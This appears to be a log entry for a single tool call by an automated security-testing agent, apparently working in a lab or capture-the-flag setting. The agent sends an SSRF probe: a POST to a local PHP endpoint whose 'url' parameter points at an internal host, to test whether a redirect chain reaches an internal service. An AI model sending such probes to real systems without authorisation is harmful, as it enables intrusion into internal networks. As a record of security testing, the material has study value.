# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察宿主 4455 302 重定向是否被跟随触达 sku_process；无新信息则收口","directly_call_identifier":"ssrf_redirect_chain_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://172.19.0.1:4455/","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"content":"宿主机 4455 服务已存活（302 确认），经 SSRF 请求 http://172.19.0.1:4455/ 验证重定向链","id":"verify_redirect_server_up","op":"doing"}],"server_name":""}
```

